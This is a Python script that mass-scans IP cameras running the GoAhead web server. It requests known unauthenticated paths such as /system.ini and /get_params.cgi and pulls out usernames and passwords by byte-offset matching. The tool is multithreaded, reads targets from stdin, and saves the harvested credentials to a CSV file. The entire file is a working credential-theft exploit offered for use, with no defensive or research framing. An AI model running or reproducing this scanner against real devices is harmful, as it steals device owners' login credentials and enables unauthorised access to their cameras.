#!/usr/bin/env python3
import sys
import re
import csv
import argparse
import concurrent.futures
from urllib.parse import urlparse
from datetime import datetime
import requests
from rich.table import Table
from rich.console import Console
from alive_progress import alive_bar


requests.packages.urllib3.disable_warnings(
    requests.packages.urllib3.exceptions.InsecureRequestWarning
)


#cred paths, not all work
PATHS = [
    "/system.ini", "/system-b.ini", "/factory.ini", "/network.ini",
    "/get_params.cgi?loginuse&loginpas", "/system.ini?loginuse&loginpas",
    "/get_params.cgi", "/login.cgi", "/cgi-bin/login.cgi",
    "/cgi-bin/users.cgi?action=getUsers", "/cgi-bin/admin/getparam.cgi",
    "/cgi-bin/hi3510/param.cgi", "/setup.cgi?next_file=net.htm",
    "/cgi-bin/supervisor/Encoders.cgi",
    "/cgi-bin/guest/Login.cgi",
    "/cgi-bin/getparam.cgi",
    "/cgi-bin/nobody/Search.cgi",
]


def is_bad_username(username):
    if not username:
        return True

    bad_usernames = {
        "loginuser",
        "loginuse",
        "username",
        "userid",
        "userlogin",
        "adminuser",
        "loginpass",
        "password",
        "passwd",
    }

    lowered = username.lower().strip()
    return lowered in bad_usernames


def is_bad_password(password):
    if not password:
        return True

    lowered = password.lower().strip()

    exact_bad = {
        "auth",
        "true",
        "false",
        "null",
        "undefined",
        "none",
        "var",
        "loginpass",
    }

    bad_fragments = [
        "loginpass",
        "loginuser",
        "inpass=",
        "var ",
        "pri=",
        "function",
        "document.",
        "<script",
        "</",
        "=",
        ";",
    ]

    if lowered in exact_bad:
        return True

    if any(fragment in lowered for fragment in bad_fragments):
        return True

    return False


class GoAheadCredThingo:
    def __init__(self, threads=120, timeout=10):
        self.console = Console()
        self.threads = threads
        self.timeout = timeout
        self.results = []     
        self.seen = set()

    #cli settings
    def parse_args(self):
        parser = argparse.ArgumentParser(description="GoAhead cred thingo")
        parser.add_argument("--threads", type=int, default=self.threads, help="Number of threads")
        parser.add_argument("--timeout", type=float, default=self.timeout, help="Timeout per request (seconds)")
        return parser.parse_args()

    #output normalizeation
    def normalize_target(self, line):
        line = line.strip().split()[0].strip()
        if not line:
            return None, None
        if not line.startswith(("http://", "https://")):
            line = "http://" + line
        parsed = urlparse(line)
        if not parsed.hostname:
            return None, None
        port = parsed.port or 80
        return f"http://{parsed.hostname}:{port}", f"{parsed.hostname}:{port}"

    #targeted byte-offset extraction
    def extract_creds(self, content):
        credentials = []
        try:
            if isinstance(content, str):
                content = content.encode('utf-8', errors='ignore')
            text_lower = content.lower()
            bad_markers = [
                b'<html',
                b'</html',
                b'<body',
                b'</body',
                b'<!doctype',
                b'is not defined',
                b'unauthorized',
                b'access error',
                b'404 not found',
                b'forbidden',
            ]

            if any(marker in text_lower for marker in bad_markers):
                return credentials

            #username pattern
            pattern = re.compile(
                b"[a-zA-Z0-9]{0,10}"
                b"(admin|user|guest|root|operator|supervisor|tech|service|manager|default|demo|666666|888888)"
                b"[a-zA-Z0-9]{0,10}"
            )
            for match in pattern.finditer(content):
                username = match.group().decode('ascii', errors='ignore').strip()
                if not username:
                    continue

                #jump ~20 bytes after username match then grab printable password
                password_start = match.end() + 20
                password_bytes = content[password_start:password_start + 40]
                pwd_match = re.search(b'[ -~]{3,30}', password_bytes)

                if pwd_match:
                    password = pwd_match.group().decode('ascii', errors='ignore').strip()

                    if is_bad_username(username):
                        continue
                    if is_bad_password(password):
                        continue
                    if len(password) > 2:
                        credentials.append((username, password))

            #dedup
            seen_local = set()
            unique = []
            for cred in credentials:
                if cred not in seen_local:
                    seen_local.add(cred)
                    unique.append(cred)
            return unique
        except:
            return credentials

    #sebd gtto get request to each path/ip
    def check_target(self, line):
        base_url, clean_target = self.normalize_target(line)
        if not base_url or clean_target in self.seen:
            return clean_target, []
        found = []

        for path in PATHS:
            try:
                r = requests.get(
                    base_url + path,
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=True,
                    headers={"User-Agent": "Mozilla/5.0"}
                )
                if r.status_code == 200:
                    creds = self.extract_creds(r.content)
                    if creds:
                        for user, pwd in creds:
                            found.append((user, pwd))
                            self.console.print(
                                f"[bold bright_green][+][/bold bright_green] "
                                f"[bold bright_cyan]{clean_target:<42}[/bold bright_cyan] "
                                f"([bold bright_yellow]{user}[/bold bright_yellow]:"
                                f"[bold bright_magenta]{pwd}[/bold bright_magenta])"
                            )
            except:
                continue

        if found:
            self.seen.add(clean_target)
            unique_creds = list(dict.fromkeys(found))
            self.results.append((clean_target, unique_creds))
        return clean_target, found

    def run(self):
        args = self.parse_args()
        self.threads = args.threads
        self.timeout = args.timeout
        targets = [line for line in sys.stdin if line.strip()]

        if not targets:
            self.console.print("[red]No targets on stdin[/red]")
            return

        print(f"[*]Running", file=sys.stderr)
        self.console.print(f"[cyan]Scanning {len(targets)} targets with {self.threads} threads...[/cyan]\n")

        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = [executor.submit(self.check_target, line) for line in targets]
            with alive_bar(len(targets), title="Scanning", bar="smooth", enrich_print=False) as bar:
                for future in concurrent.futures.as_completed(futures):
                    future.result()
                    bar()

        # final rich table
        if not self.results:
            self.console.print("[yellow]No credentials found.[/yellow]")
            return

        table = Table(title="Camera Credentials", show_header=True, header_style="bold magenta", show_lines=True)
        table.add_column("Target", style="cyan", justify="left")
        table.add_column("Username", style="magenta", justify="left")
        table.add_column("Password", style="green", justify="left")

        for clean_target, creds in self.results:
            for user, pwd in creds:
                table.add_row(clean_target, user, pwd)

        self.console.print("\n")
        self.console.print(table)
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        csv_name = f"goahead_creds_{ts}.csv"

        with open(csv_name, "w", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow(["target", "username", "password"])
            for clean_target, creds in self.results:
                for user, pwd in creds:
                    writer.writerow([clean_target, user, pwd])

        self.console.print(f"\n[green]Saved to {csv_name}[/green]")
        self.console.print(f"[green]Targets with creds: {len(self.results)}[/green]")


if __name__ == "__main__":
    scanner = GoAheadCredThingo()
    scanner.run()
